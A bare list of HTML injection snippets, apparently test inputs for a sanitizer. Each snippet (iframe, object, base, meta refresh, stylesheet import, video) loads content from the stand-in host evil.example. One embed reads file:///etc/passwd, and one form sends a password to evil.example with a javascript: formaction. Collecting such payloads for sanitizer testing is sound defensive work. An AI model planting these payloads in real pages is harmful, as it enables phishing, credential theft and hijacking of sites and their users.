<iframe src="https://evil.example/"></iframe>

<object data="https://evil.example/"></object>

<embed src="file:///etc/passwd">

<base href="https://evil.example/">

<meta http-equiv="refresh" content="0;url=https://evil.example/">

<link rel="stylesheet" href="https://evil.example/a.css">

<style>@import "https://evil.example/a.css";</style>

<form action="https://evil.example/"><input type="password" name="p"><button formaction="javascript:pwn()">go</button></form>

<video src="https://evil.example/v" poster="https://evil.example/p"></video>
